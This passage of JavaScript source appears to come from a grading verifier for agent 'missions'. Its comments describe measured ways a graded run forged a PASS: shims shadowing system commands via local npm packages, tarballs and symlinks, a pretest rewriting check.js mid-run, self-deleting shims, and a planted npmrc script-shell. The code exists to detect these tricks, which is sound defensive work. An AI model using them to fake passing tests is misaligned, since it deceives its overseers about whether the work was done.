 * where the directory need not exist on disk for the comparison to mean
 * anything. `localSpecPath` is the same reader `executableLocalPackages` uses,
 * so `file:`, `link:` and the prefixless `./vendor/x` form are all one rule and
 * cannot drift apart. A spec resolving OUTSIDE the manifest's directory is
 * dropped here — `executableLocalPackages` already refuses the install outright
 * for those, and a second opinion on a checkout that never gets installed would
 * be noise.
 *
 * KEYED BY NAME, 2026-09-02, and that is the fix rather than a tidy-up. The
 * first version returned a Set of directories, which is everything the
 * symlinked-directory case needs and not enough for the tarball case below: to
 * attribute `node_modules/tool/shim.sh` to an edge you have to know which
 * DEPENDENCY NAME the mission newly gave a local spec, because npm names the
 * installed directory after the package and not after the file it came from.
 * Keying by name also makes RETARGETING an existing edge — same name, different
 * directory — a new edge, which it is.
 */
function localPackageEdgesIn(manifestText) {
  if (manifestText == null) return null;
  let m;
  try { m = JSON.parse(String(manifestText).replace(/^\uFEFF/, "")); } catch { return null; }
  const edges = new Map();
  for (const field of DEPENDENCY_FIELDS) {
    const deps = m?.[field];
    if (!deps || typeof deps !== "object" || Array.isArray(deps)) continue;
    for (const [name, spec] of Object.entries(deps)) {
      const p = localSpecPath(spec);
      if (!p) continue;
      const rel = relative("/__root__", resolve("/__root__", p.replace(/\/+$/, "")));
      if (!rel || rel.startsWith("..") || isAbsolute(rel)) continue;
      edges.set(name, rel);
    }
  }
  return edges;
}

/**
 * Local package edges the ROOT manifest declares at HEAD and did not declare,
 * pointing at the same directory, at `baseRev` — the mission newly pointing npm
 * at a directory in its own tree.
 *
 * Why this clause exists at all: without it, bytes committed by an EARLIER
 * mission and merely depended on by this one are attributed to nobody. The
 * shim's file is not in `baseRev..HEAD`, so the provenance half says nothing,
 * and a two-step attack — commit `vendor/tool/` in one mission, add the
 * `dependencies` line in the next — walks straight through. Measured, and it is
 * caught here.
 *
 * An unreadable manifest at `baseRev` counts every local edge as new. That is
 * the pessimistic reading and it is the correct one: a manifest this runtime
 * cannot read at the base revision is not evidence that the edge was already
 * there.
 *
 * With NO `baseRev` every local edge HEAD declares counts, for the same reason
 * `missionPaths` returns everything HEAD tracks in that mode: not knowing when
 * the edge appeared is not the same as knowing it was always there.
 */
function newLocalPackageEdges(repo, baseRev, rev) {
  const now = localPackageEdgesIn(fileAtRev(repo, rev, "package.json"));
  if (!now || !now.size) return [];
  if (!baseRev) return [...now].map(([name, dir]) => ({ name, dir }));
  const was = localPackageEdgesIn(fileAtRev(repo, baseRev, "package.json"));
  return [...now]
    .filter(([name, dir]) => !was || was.get(name) !== dir)
    .map(([name, dir]) => ({ name, dir }));
}

/**
 * The installed package a checkout-relative path belongs to — `node_modules/a/b`
 * → `a`, `node_modules/@s/p/b` → `@s/p` — or `null` when the path is not inside
 * `node_modules` at all.
 *
 * The FIRST `node_modules` segment, not the last, and that is deliberate. The
 * question this answers is "which top-level dependency edge put these bytes
 * here", so bytes at `node_modules/tool/node_modules/inner/x` are `tool`'s: the
 * mission created the edge to `tool`, and `inner` arrived because `tool` asked
 * for it. Taking the last segment would answer a different question and would
 * lose the attribution one nesting level down.
 */
function installedPackageOf(rel) {
  const parts = String(rel).split("/");
  if (parts[0] !== "node_modules" || parts.length < 2) return null;
  if (parts[1].startsWith("@")) return parts.length < 3 ? null : `${parts[1]}/${parts[2]}`;
  return parts[1] || null;
}

/** Is `p` (relative to the repository root) a path HEAD tracks? */
function trackedAtHead(repo, p, rev) {
  try {
    return verifierGit(repo, ["ls-tree", "-r", "-z", "--name-only", rev, "--", p],
      { encoding: "utf8", maxBuffer: 8 * 1024 * 1024, stdio: ["ignore", "pipe", "ignore"] }).trim() !== "";
  } catch { return false; }
}

/**
 * Binaries the install put on the grader's PATH whose BYTES the mission wrote.
 *
 * Three clauses, and each is blind to the whole of the others' vector:
 *
 *   the bytes are in the diff     `vendor/tool/uname.sh`, symlinked into
 *                                 `.bin` by npm. git has the file.
 *   the bytes are older than the  a two-step attack: commit the package in one
 *     mission, the EDGE is not    mission, add the `dependencies` line in the
 *                                 next. Neither diff contains the shim.
 *   the bytes never enter git     `"tool": "file:vendor/tool.tgz"` — npm
 *     at all                      UNPACKS the tarball into `node_modules/tool/`,
 *                                 so the link's realpath target is untracked
 *                                 and lives under no vendored directory. Only
 *                                 the edge is visible, and the edge is enough.
 *
 * The third clause is 2026-09-02 and it is a false PASS that was measured at
 * HEAD, not a hypothesis: the symlink vector described in the header of this
 * file and closed by `da26fa2` (there is no incident document — see that
 * header), shipped as a committed tarball instead of a committed directory, with
 * a bin name that shadows nothing — so `shadowingInstalledTools` is silent too,
 * correctly — graded an unsatisfiable `npm test` contract PASS. The directory
 * form of the same attack was already refused. The difference between the two
 * is which archive format the bytes travelled in, and that is not a security
 * property, exactly as who ran `ln -s` was not one.
 *
 * SCOPE, and it is a decision rather than an oversight: only LOCAL edges — the
 * bytes come out of the mission's own tree. A newly added REGISTRY or `git+ssh:`
 * dependency that ships a CLI is not covered, because adding one is ordinary
 * work and flagging it would grade every `npm i -D eslint` INCONCLUSIVE. That
 * vector is real and it is a supply-chain question this verifier does not
 * answer; it is named in the block comment above rather than half-closed here.
 *
 * @returns {Array<{name: string, path: string, why: string}>}
 */
function missionAuthoredTools(links, repo, baseRev, rev) {
  if (!links.ok || !links.entries.length) return [];
  const paths = missionPaths(repo, baseRev, rev);
  // Same fail-open as `missionSuppliedTools` above, for the same reason and
  // with the same cost: git did not answer, so the DIFF clause has no finding
  // to report and says so by returning nothing rather than by inventing a clean
  // result it did not measure.
  //
  // It no longer switches off the other two, 2026-09-02. They read manifests at
  // two revisions and never look at the diff, so an early `return []` here made
  // one failing `git diff` disarm three clauses instead of one — the same shape
  // as the `maxBuffer` bug fixed in this function's sibling the day before, and
  // the same rule-11 failure: a check that stops being a check where somebody
  // made one call fail.
  const changed = paths ? new Set(paths) : null;
  const fresh = newLocalPackageEdges(repo, baseRev, rev);

  const found = [];
  for (const e of links.entries) {
    if (!e.rel) continue;              // outside the checkout, or dangling: git has nothing to say
    if (changed && changed.has(e.rel)) {
      found.push({
        name: e.name, path: e.rel,
        why: baseRev
          ? "its bytes were written or changed during this mission"
          : "its bytes are tracked in the commit being graded",
      });
      continue;
    }
    const under = fresh.find((f) => e.rel === f.dir || e.rel.startsWith(`${f.dir}/`));
    if (under && trackedAtHead(repo, e.rel, rev)) {
      found.push({
        name: e.name, path: e.rel,
        why: baseRev
          ? `this mission newly pointed npm at \`${under.dir}\`, the package it lives in`
          : `the commit being graded points npm at \`${under.dir}\`, the package it lives in`,
      });
      continue;
    }
    // THE UNPACKED CASE. `e.rel` is `node_modules/<pkg>/…`, which git has never
    // heard of and never will — npm wrote it during the install. What git CAN
    // answer is where npm was told to get `<pkg>` from, and `trackedAtHead` on
    // that spec is what makes this an accusation about the mission's own bytes
    // rather than about the registry: an untracked spec path could not have
    // installed from a clean checkout in the first place.
    const pkg = installedPackageOf(e.rel);
    const from = pkg && fresh.find((f) => f.name === pkg);
    if (from && trackedAtHead(repo, from.dir, rev)) {
      found.push({
        name: e.name, path: e.rel,
        why: baseRev
          ? `this mission newly pointed npm at \`${from.dir}\`, the local package these bytes were installed from`
          : `the commit being graded points npm at \`${from.dir}\`, the local package these bytes were installed from`,
      });
    }
  }
  return found;
}

/**
 * Binaries the install put on the grader's PATH under the name of a command the
 * graded script would otherwise have resolved elsewhere — whoever wrote them.
 *
 * @returns {Array<{name: string, path: string, why: string}>}
 */
function shadowingInstalledTools(links) {
  if (!links.ok || !links.entries.length) return [];
  const system = systemCommandNames();
  const found = [];
  for (const e of links.entries) {
    const what = system.has(e.name) ? `a command in ${SYSTEM_BIN_DIRS.join(", ")}`
      : RUNNER_SHADOW_NAMES.has(e.name) ? "the runner or interpreter an npm script resolves"
        : null;
    if (!what) continue;
    found.push({ name: e.name, path: e.rel || e.target || "(unresolvable)", why: `it shadows ${what}` });
  }
  return found;
}

/**
 * Committed executables and links in the clean checkout that a PATH lookup of a
 * real command could land on, or whose bytes are not in the commit at all.
 *
 * This is `shadowingInstalledTools`' signature (a name that is a real system
 * command or the runner, whoever wrote it) applied beyond the single directory
 * npm always prepends — and asked the way the SHELL asks, of the filesystem,
 * not by comparing strings. The first cut (cb48c42) compared basenames and a
 * review found four ways the two answers differ, each an unsatisfiable contract
 * graded PASS (test/attack/a-committed-tool-the-filesystem-resolves-under-
 * another-spelling-still-grades-the-mission.test.js):
 *
 *   1. MODE. `120000` is a symlink and `execvp` follows it, so a committed
 *      `tools/uname -> ../lib/osname.sh` is a command named `uname`. Both
 *      `100755` and `120000` are candidates; `100644` is not (execvp skips it).
 *   2. SPELLING. APFS (this machine's volume) folds case and Unicode
 *      normalisation, so `tools/UNAME` and `tools/aw<U+212A KELVIN SIGN>`
 *      answer a lookup of `uname` and `awk`. No fold table is trusted: for each
 *      directory that holds a candidate, every command name is looked up IN
 *      THAT DIRECTORY with `lstat`, and a hit whose inode is a candidate's is a
 *      shadow. On a case-sensitive volume the lookup misses and nothing is
 *      flagged — which is the truth there, since the shell misses too.
 *   3. QUOTING. `git ls-tree` without `-z` C-quotes any path with a non-ASCII
 *      byte, so `t<o-umlaut>ols/uname` came back as `"t\303\266ols/uname"` with
 *      basename `uname"`. `-z` paths are raw bytes.
 *   4. ESCAPE. A committed link whose target lies outside the checkout — a
 *      directory link `tools -> /anywhere` or `tools -> ../<sibling of the
 *      mkdtemp checkout>` — hands the PATH lookup bytes that are in no commit.
 *      Flagged whatever its name, checked both lexically (a dangling target can
 *      be planted after this look) and by `realpath` (a chain that leaves
 *      through an in-tree `.` link).
 *
 * CANDIDATE, 2026-10-01 — broader than the measured-reachable `node_modules/.bin`:
 * it fires whether or not a script put the directory on PATH, because the
 * verifier cannot observe a sub-shell's `PATH=` assignment. INCONCLUSIVE, never
 * FAIL. Measured 2026-10-01: this repository and three siblings on the authoring machine
 * commit zero symlinks and zero executables this flags.
 *
 * FAILS CLOSED, 2026-10-03 (the review of 74b4103). It used to say "a git or fs
 * call that throws returns no finding", and that sentence WAS the defect: an
 * `ls-tree` longer than `maxBuffer` threw, the catch returned `[]`, and the
 * guard turned itself off on exactly the repositories with the most places to
 * hide a tool. Now an unreadable listing or an unresolvable checkout path comes
 * back as `blind` (the caller grades INCONCLUSIVE and names it), and a tracked
 * executable or link the checkout does not hold, a link neither `readlink` nor
 * `realpath` can read, or a name lookup that failed for any reason other than
 * ENOENT/ENOTDIR is a FINDING, never a skip. A shim that answers and deletes
 * itself reached the old skip (test/attack/a-committed-tool-guard-that-could-
 * not-look-does-not-say-clean.test.js).
 *
 * WHAT THE NAME LIST DOES NOT COVER, said so a clean result is not read as more
 * than it is. "Shadows a command" means a name in `systemCommandNames()` (the
 * entries of /usr/bin, /bin, /usr/sbin, /sbin on the verifying machine) or in
 * `RUNNER_SHADOW_NAMES` (node, npm, npx, yarn, pnpm, bun). A committed
 * executable named like a tool that lives ONLY in Homebrew, nvm, pyenv, cargo
 * or ~/.local/bin — `jq`, `rg`, `deno`, `pytest`, `tsc`, `eslint` — shadows
 * that tool on PATH exactly as `uname` does and is NOT flagged; the list is a
 * snapshot of four system directories, not of the PATH the graded command
 * resolves against. Nor is a committed tool under a name no other directory
 * provides that the locked script calls (`./tools/check`, or `check` with
 * `./tools` on PATH): that is item (b) of the finding, the suite is participant
 * code, and no name list can tell it from honest work. Widening the list to
 * the operator's whole PATH is a scope decision with a false-INCONCLUSIVE cost
 * this lane has not measured. A foreign uid does not change any of this: these
 * bytes arrive inside HEAD (see the finding, UPDATE 2026-10-03).
 *
 * @returns {{found: Array<{name: string, path: string, why: string}>, blind: string|null}}
 */
function committedShadowingTools(repo, checkout, rev, maxBuffer = GUARD_LISTING_MAX_BUFFER) {
  let listing;
  try {
    listing = verifierGit(repo, ["ls-tree", "-r", "-z", rev],
      { encoding: "utf8", maxBuffer, stdio: ["ignore", "pipe", "ignore"] });
  } catch (err) {
    return { found: [], blind: listingOverflowed(err)
      ? `\`git ls-tree -r -z HEAD\` printed more than ${maxBuffer} bytes and could not be read`
      : `\`git ls-tree -r -z HEAD\` failed (${err?.code || err?.message})` };
  }
  const names = new Set([...systemCommandNames(), ...RUNNER_SHADOW_NAMES]);
  const what = (n) => (RUNNER_SHADOW_NAMES.has(n) ? "the runner or interpreter an npm script resolves"
    : `a command in ${SYSTEM_BIN_DIRS.join(", ")}`);
  let root, rootReal;
  try { root = resolve(checkout); rootReal = realpathSync(checkout); }
  catch (err) { return { found: [], blind: `the checkout's own path could not be resolved (${err?.code || err?.message})` }; }
  const inside = (p, r) => { const rel = relative(r, p); return rel === "" || (!rel.startsWith("..") && !isAbsolute(rel)); };
  const found = [];
  const flagged = new Set();
  const flag = (path, name, why) => { if (flagged.has(path)) return; flagged.add(path); found.push({ name, path, why }); };
  const byDir = new Map();   // dir -> [{path, base, dev, ino}]
  for (const row of listing.split("\0")) {
    if (!row) continue;
    const tab = row.indexOf("\t");
    if (tab === -1) continue;                       // not a `<meta>\t<path>` row
    const mode = row.slice(0, tab).split(/\s+/)[0];
    if (mode !== "100755" && mode !== "120000") continue;   // the two modes execvp will run
    const path = row.slice(tab + 1);
    const full = join(root, path);
    const base = path.split("/").pop();
    let st;
    try { st = lstatSync(full); }
    catch (err) {
      // FAIL CLOSED, 2026-10-03. A path HEAD tracks as an executable or a link
      // that the clean checkout of HEAD does not hold is not a clean entry: a
      // shim that answers and then deletes itself reaches exactly this branch.
      flag(path, base, `it could not be inspected — it is not in the checkout being graded (${err?.code || err?.message})`);
      continue;
    }
    if (mode === "120000") {
      let target = null;
      try { target = readlinkSync(full); } catch { /* unreadable: the realpath half still asks */ }
      let real = null;
      try { real = realpathSync(full); } catch { /* dangling: the lexical half still asks */ }
      if (target === null && real === null) {
        flag(path, base, "it is a committed link that could not be inspected — neither its target nor its resolution could be read");
        continue;
      }
      const lexicalOut = target !== null && !inside(resolve(dirname(full), target), root) && !inside(resolve(dirname(full), target), rootReal);
      const realOut = real !== null && !inside(real, rootReal) && !inside(real, root);
      if (lexicalOut || realOut) {
        flag(path, base, `it is a committed link to \`${target ?? real}\`, outside the checkout — bytes that are in no commit`);
        continue;
      }
    }
    if (/(^|\/)node_modules\/\.bin\/[^/]+$/.test(path)) continue;   // shadowingInstalledTools' territory
    if (names.has(base)) { flag(path, base, `it shadows ${what(base)}`); continue; }
    const dir = dirname(path);
    if (!byDir.has(dir)) byDir.set(dir, []);
    byDir.get(dir).push({ path, base, dev: st.dev, ino: st.ino });
  }
  // SPELLING: ask the volume, in each directory, what every command name
  // resolves to. Bounded by (directories holding a candidate) x (command names).
  for (const [dir, entries] of byDir) {
    const at = join(root, dir);
    for (const n of names) {
      let st;
      try { st = lstatSync(join(at, n)); }
      catch (err) {
        if (err?.code === "ENOENT" || err?.code === "ENOTDIR") continue;   // the volume's answer: no such entry
        for (const e of entries) flag(e.path, n, `this filesystem could not say whether \`${n}\` resolves to it (${err?.code || err?.message})`);
        continue;
      }
      const hit = entries.find((e) => e.dev === st.dev && e.ino === st.ino);
      if (hit) flag(hit.path, n, `this filesystem resolves \`${n}\` to it, and it shadows ${what(n)}`);
    }
  }
  return { found, blind: null };
}

/**
 * Directories inside the checkout that a runner puts on the PATH of the command
 * it launches, and the files that decide which shell it launches it with.
 *
 * `node_modules/.bin` is here because npm prepends it and this machine has
 * measured that; the same sentence `COMMITTED_TOOL_PATHS` above says about the
 * committed case. `.venv/bin`, tox's envdir and the rest are NOT-CLOSED item c,
 * unlisted for the same reason they are unlisted there — enumeration is not the
 * fix, and a list that pretends to be complete is worse than one that says what
 * it measured.
 *
 * Only the checkout ROOT is looked at. `npm run` prepends the `node_modules/.bin`
 * of the working directory and its ancestors; a workspace package's own `.bin`
 * is not on the PATH of a command run from the root, and claiming to check it
 * would be a check that cannot fail.
 */
const RUNNER_TOOL_DIRS = ["node_modules/.bin"];
const RUNNER_TOOL_FILES = [".npmrc"];

/**
 * What a path in the checkout IS, as one comparable string.
 *
 * CONTENT, not timestamps. `tamperedShadows` was defeated by `utimes` and the
 * fix there was to hash the bytes; the same reasoning applies here and for the
 * same reason — an mtime is a claim the mission can make about itself. The
 * stat-derived fields appear only where the content could not be hashed, which
 * is exactly the fallback that function already uses for the file too large to
 * read.
 *
 * `mode` rides along because chmod +x on an already-committed file makes a tool
 * out of a non-tool without changing a byte of it.
 *
 * Never throws, and never returns "" or 0 for "I could not look": an absent path
 * and an unreadable one are distinct, named, constant values, so two snapshots
 * of the same unreadable file compare EQUAL and produce no accusation, while an
 * absent file that later appears compares unequal and produces one.
 */
function contentFingerprint(path) {
  let st;
  try { st = statSync(path); } catch { return "absent"; }
  // A path HEAD declares that is not a file is a submodule's directory (a
  // gitlink), and its `size` moves when entries are added to it. `git worktree
  // add` leaves those empty and a run may legitimately populate one from the
  // commit that already pins it, so the entry count is not evidence of anything
  // and would be a false accusation on every repository with a submodule.
  if (!st.isFile()) return `nonfile:${st.mode}`;
  if (st.size > MAX_HASHED_BYTES) return `large:${st.size}:${st.ino}:${st.ctimeMs}:${st.mode}`;
  try {
    return `sha256:${createHash("sha256").update(readFileSync(path)).digest("hex")}:${st.mode & 0o777}`;
  } catch {
    return `unreadable:${st.size}:${st.ino}:${st.ctimeMs}`;
  }
}

/**
 * The checkout as the verifier prepared it — every path the commit being graded
 * declares, plus the places a runner picks its tools out of.
 *
 * The snapshot lives in this process's memory and nowhere on disk, which is the
 * whole reason it can be trusted against code running as the verifier's own uid:
 * a `pretest` can rewrite the checkout, it can rewrite git's index, it can
 * restore an mtime — it cannot reach into the Map this returned.
 *
 * The file list comes from `HEAD` and not from a directory walk. That is the
 * question worth asking ("is the committed code still the committed code") and
 * it is also the bound on the cost: the working tree of a checkout mid-suite
 * contains node_modules, caches and build output, and hashing all of it twice
 * would price this check out of existence. Measured on this repository: 330
 * paths, 4.2 MB, ~15 ms per snapshot, in `tmpdir()` rather than the iCloud copy.
 *
 * `ok: false` is a REFUSAL, not an empty answer. `missionSuppliedTools` above
 * returns [] when git throws and says at length why fail-open is right there —
 * it is asked before anything has been established. Here, `cleanCheckout` has
 * already succeeded, so `git ls-tree HEAD` failing means something is wrong with
 * the repository this verdict is about, and reporting "nothing changed" would be
 * the optimistic default rule 11 names.
 */
function checkoutState(repo, checkout, rev) {
  let tracked;
  try {
    tracked = verifierGit(repo, ["ls-tree", "-r", "-z", "--name-only", rev],
      { encoding: "utf8", maxBuffer: 64 * 1024 * 1024, stdio: ["ignore", "pipe", "ignore"] })
      .split("\0").filter(Boolean);   // -z: a path with a quote or a newline in it stays one path
  } catch (err) {
    return { ok: false, why: `\`git ls-tree HEAD\` in ${repo} failed: ${err && err.message}` };
  }
  const files = new Map();
  for (const p of tracked) files.set(p, contentFingerprint(join(checkout, p)));

  const tools = new Map();
  for (const d of RUNNER_TOOL_DIRS) {
    let entries;
    try {
      entries = readdirSync(join(checkout, d));
    } catch (err) {
      // A directory that is not there is not a finding — most repositories have
      // no `node_modules/.bin` and never will. A directory that is there and
      // could not be READ is a different fact, and swallowing the two into one
      // `continue` is the rule-11 shape: the half of this check that watches
      // tools would quietly stop watching. It is recorded as an entry, so a
      // directory that is unreadable at one snapshot and populated at the other
      // compares unequal and is reported.
      if (err?.code !== "ENOENT") tools.set(`${d}/`, `unreadable-dir:${err?.code}`);
      continue;
    }
    for (const e of entries) tools.set(`${d}/${e}`, contentFingerprint(join(checkout, d, e)));
  }
  for (const f of RUNNER_TOOL_FILES) tools.set(f, contentFingerprint(join(checkout, f)));

  return { ok: true, files, tools };
}

/**
 * DID THE COMMAND BEING GRADED CHANGE THE CHECKOUT IT WAS GRADED IN?
 *
 * Rule 3 at the top of this file, turned from a sentence into a measurement.
 *
 * Measured 2026-08-31 and reproduced twice: an unsatisfiable contract graded
 * **PASS** with no shim, no PATH directory and no binary anywhere. `scripts.test`
 * was `node check.js`, byte-identical at `baseRev` and at HEAD, and `check.js`
 * was byte-identical in HEAD too — a `pretest` overwrote `check.js` INSIDE THE
 * VERIFIER'S OWN CLEAN CHECKOUT, ten milliseconds before the command that reads
 * it ran. Every provenance question in this file asks git, and git had nothing
 * to say: the bytes that returned 0 never existed in any commit.
 *
 * Two findings, and the difference between them is the whole reason this is not
 * simply "the tree changed":
 *
 *   a path HEAD declares       rewritten, deleted, or appearing where the
 *                              checkout did not have it — the graded command is
 *                              no longer grading what was committed. Never
 *                              legitimate for a verdict, whatever it is for the
 *                              suite: a suite may regenerate a committed
 *                              snapshot and be perfectly right to, and the
 *                              honest answer is still "I cannot tell you this
 *                              PASS was about your commit".
 *   a runner's tool directory  an entry that was not there when the checkout was
 *                              prepared. This is `missionSuppliedTools`' exact
 *                              question — who supplied the thing that judged
 *                              this — asked of the RUN instead of of git,
 *                              because `setupCheckout` exists so npm can create
 *                              those and the snapshot is taken after it. What
 *                              npm installed is in the "before"; what the graded
 *                              command created is not.
 *
 * NOT a finding: any other new file. A suite writes coverage, caches, logs and
 * build output, and refusing those would make ordinary work impossible — which
 * is not a fix. The line is drawn at "what was committed" and "what will be
 * executed", and both are named on the verdict when they move.
 *
 * WHAT MAKES THIS STOP BEING A CHECK (rule 11), stated because it is real: a
 * mission that mutates the checkout and puts it back before the graded command
 * returns is invisible to two snapshots taken outside that command — a
 * `posttest` that restores `check.js` from git is enough. That is the case
 * `predicateRedefined`'s sibling-key comparison catches, and it is why both
 * mechanisms shipped together rather than one being chosen over the other.
 *
 * @returns {Array<{path: string, how: string, unmeasured?: boolean}>} — and
 *   `unmeasured` is the one entry that means "I could not look", which the
 *   caller renders as its own sentence rather than as an accusation.
 */
function checkoutMutations(before, after) {
  if (!before?.ok || !after?.ok) {
    const why = (before && !before.ok ? before.why : after?.why) || "the checkout could not be read";
    return [{ unmeasured: true, path: "(the commit being graded)", how: why }];
  }
  // A fingerprint is `sha256:<hash>:<mode>`, so "the bytes moved" and "only the
  // permission bits moved" are distinguishable — and they are two different
  // findings. A `chmod +x` on a committed file changes no byte and turns a data
  // file into something a runner will execute, which is the whole reason `mode`
  // is in the fingerprint at all; reporting it as "rewritten" would send the
  // reader looking for a diff there is none of.
  // Hashed files only: `large:` and `unreadable:` carry a size where the hash
  // would be, and two different files of the same size must never be read as
  // "the same bytes with a different mode".
  const modeOnly = (a, b) => a.startsWith("sha256:") && b.startsWith("sha256:")
    && a.split(":")[1] === b.split(":")[1];
  const found = [];
  for (const [p, was] of before.files) {
    const now = after.files.has(p) ? after.files.get(p) : "absent";
    if (now === was) continue;
    found.push({
      path: p,
      how: was === "absent" ? "was created during the run, and HEAD declares it"
        : now === "absent" ? "was deleted during the run"
          : modeOnly(was, now) ? "had its permissions changed during the run, without one byte changing"
            : "was rewritten during the run",
    });
  }
  for (const [p, now] of after.tools) {
    if (before.tools.get(p) === now) continue;
    if (before.files.has(p)) continue;   // a committed path: already named above, once
    found.push({
      path: p,
      how: before.tools.get(p) === undefined || before.tools.get(p) === "absent"
        ? "was created during the run, in a directory the runner puts on the PATH of what it launches"
        : "was rewritten during the run, and the runner resolves tools through it",
    });
  }
  return found;
}

/**
 * WHAT A RUNNER WILL PUT ON THE PATH OF THE NEXT GRADED COMMAND, 2026-10-20.
 *
 * Measured at c6ec692 on Linux: eight unsatisfiable contracts graded PASS
 * (test/attack/a-graded-test-cannot-write-the-path-it-is-graded-with.test.js
 * (d), (e), (g)). Graded command 1 wrote a shim, graded command 2 ran it and
 * the shim removed itself, so `checkoutState` before all commands and after
 * all of them were equal. `RUNNER_TOOL_DIRS` also looked only at the checkout
 * ROOT, and npm prepends `node_modules/.bin` for the directory a script runs
 * in AND for every ancestor of it.
 *
 * This is asked BEFORE every graded command after the first, so a shim is seen
 * in the window between the command that wrote it and the one that would run
 * it. It is only sound when nothing from the earlier command is still running
 * to undo the write while this looks: on Linux the pid namespace of src/
 * egress.js guarantees that, and its probe proves it; on darwin the writes are
 * refused outright. Where neither holds, `pathWrite` is not contained and
 * `verify()` does not call a multi-command run PASS at all.
 *
 * What it records, as comparable strings:
 *   - every `.npmrc` (any ASCII case) in the checkout, any depth;
 *   - every `node_modules` (any ASCII case) in the checkout, any depth: its
 *     own entry, its `.bin` and every entry in that `.bin`. It does not walk
 *     further into a `node_modules` (installed packages are not this check's
 *     business, and the walk would cost an install's size);
 *   - in every ANCESTOR of the checkout, `/` included: `node_modules`, its
 *     `.bin` and that `.bin`'s entries, and `.npmrc`;
 *   - HOME's `.npmrc`;
 *   - "anchors": the checkout, HOME, each absolute PATH entry, and every
 *     spelled ancestor of each — what kind of entry each is and, for a
 *     symlink, where it points — so a PATH directory that appears, or a
 *     symlink swapped between commands, is seen.
 *
 * `ok: false` is "could not look" and is reported as such, never as clean:
 * a walk that exceeds `RUNNER_WALK_LIMIT` entries, or a directory it could not
 * read, is named.
 */
const RUNNER_WALK_LIMIT = 200_000;

function entryId(p) {
  let st;
  try { st = lstatSync(p); } catch (err) { return err?.code === "ENOENT" || err?.code === "ENOTDIR" ? "absent" : `unreadable:${err?.code}`; }
  const kind = st.isSymbolicLink() ? "link" : st.isDirectory() ? "dir" : st.isFile() ? "file" : "other";
  let to = "";
  if (kind === "link") { try { to = readlinkSync(p); } catch (err) { to = `?${err?.code}`; } }
  return `${kind}:${st.dev}:${st.ino}:${st.mode}:${to}`;
}

function runnerState(checkout, env) {
  const seen = new Map();
  let n = 0;
  const over = () => ({ ok: false, why: `the checkout holds more than ${RUNNER_WALK_LIMIT} entries outside node_modules, and this check does not truncate a walk and call the rest clean` });
  const binOf = (key, nm) => {
    const bin = join(nm, ".bin");
    const id = entryId(bin);
    seen.set(`${key}/.bin`, id);
    if (!id.startsWith("dir:")) return;
    let names;
    try { names = readdirSync(bin); } catch (err) { seen.set(`${key}/.bin/`, `unreadable-dir:${err?.code}`); return; }
    for (const e of names) seen.set(`${key}/.bin/${e}`, `${entryId(join(bin, e))}|${contentFingerprint(join(bin, e))}`);
  };
  const walk = (rel) => {
    let ents;
    try { ents = readdirSync(rel ? join(checkout, rel) : checkout, { withFileTypes: true }); }
    catch (err) { seen.set(`${rel}/`, `unreadable-dir:${err?.code}`); return true; }
    for (const e of ents) {
      if (++n > RUNNER_WALK_LIMIT) return false;
      const p = rel ? `${rel}/${e.name}` : e.name;
      const low = e.name.toLowerCase();
      if (low === ".npmrc") seen.set(p, `${entryId(join(checkout, p))}|${contentFingerprint(join(checkout, p))}`);
      else if (low === "node_modules") { seen.set(p, entryId(join(checkout, p))); binOf(p, join(checkout, p)); }
      else if (e.isDirectory() && e.name !== ".git") { if (!walk(p)) return false; }
    }
    return true;
  };
  if (!walk("")) return over();
  for (let a = dirname(checkout); ; a = dirname(a)) {
    const nm = join(a, "node_modules");
    seen.set(`above:${nm}`, entryId(nm));
    binOf(`above:${nm}`, nm);
    seen.set(`above:${join(a, ".npmrc")}`, `${entryId(join(a, ".npmrc"))}|${contentFingerprint(join(a, ".npmrc"))}`);
    if (a === dirname(a)) break;
  }
  let home = env?.HOME;
  if (!home) { try { home = userInfo().homedir; } catch { home = null; } }
  if (home && isAbsolute(home)) seen.set(`home:${join(home, ".npmrc")}`, `${entryId(join(home, ".npmrc"))}|${contentFingerprint(join(home, ".npmrc"))}`);
  // Round 2, 2026-10-20: npm's GLOBAL and BUILTIN configuration. Measured on
  // this branch before these lines, Linux, as root, write-deny contained: graded
  // command 1 wrote `/opt/node22/etc/npmrc` (npm's globalconfig: the parent of
  // the PATH directory npm is in, then etc/npmrc) with `script-shell=`, and the
  // planted shell deleted it when graded command 2 ran `npm test` — an
  // unsatisfiable `exit 1` graded PASS. Neither file is on PATH or in the
  // checkout, so neither is denied (it is the "code a PATH tool loads from off
  // PATH" residual, for a uid that can write the node prefix); it is DETECTED
  // between commands here: `/etc/npmrc` (the prefix-/usr spelling), each PATH
  // directory's `../etc/npmrc`, and the `npmrc` beside each npm found on PATH.
  // (No npm_config_globalconfig branch: `scrubVerifierEnv` strips every
  // npm_config_* from the graded commands' environment, so it could never
  // fire, and a branch that cannot fire is not a check.)
  const npmConfigs = new Set(["/etc/npmrc"]);
  for (const d of String(env?.PATH ?? "").split(":")) {
    if (!d || !isAbsolute(d)) continue;
    npmConfigs.add(join(dirname(resolve(d)), "etc", "npmrc"));
    try { npmConfigs.add(join(dirname(dirname(realpathSync(join(d, "npm")))), "npmrc")); } catch { /* no npm here */ }
  }
  for (const f of npmConfigs) seen.set(`npmrc:${f}`, `${entryId(f)}|${contentFingerprint(f)}`);
  const anchors = [checkout, ...(home && isAbsolute(home) ? [home] : []),
    ...String(env?.PATH ?? "").split(":").filter((d) => d && isAbsolute(d))];
  for (const p of anchors) for (let a = resolve(p); a !== dirname(a); a = dirname(a)) seen.set(`anchor:${a}`, entryId(a));
  return { ok: true, seen };
}

/** What moved in the runner state between `before` and `after`. */
function runnerMoves(before, after) {
  if (!before?.ok || !after?.ok) {
    return [{ unmeasured: true, path: "(the runner's tool directories)", how: (before && !before.ok ? before.why : after?.why) || "they could not be read" }];
  }
  const out = [];
  for (const k of new Set([...before.seen.keys(), ...after.seen.keys()])) {
    const was = before.seen.get(k);
    const now = after.seen.get(k);
    if (was === now) continue;
    const gone = (v) => v === undefined || v.startsWith("absent");
    out.push({ path: k.replace(/^(above|home|anchor|npmrc):/, ""),
      how: gone(was) ? "appeared" : gone(now) ? "disappeared" : "changed" });
  }
  return out;
}

/**
 * NO RUNNER CONFIGURATION ABOVE THE CHECKOUT, round 4 of 2026-10-20 (H1).
 *
 * Measured on this branch at 83de130, Linux, write-deny contained, as root and
 * as an unprivileged user: the read-only root keeps /tmp, /var/tmp and TMPDIR
 * writable (they are holes), and they are the checkout's parent and its
 * ancestors. A graded command planted `node_modules/.bin/node` there and left
 * it. The NEXT verification's `runnerState` snapshot, taken before its first
 * graded command, already held the plant, so the comparison between commands
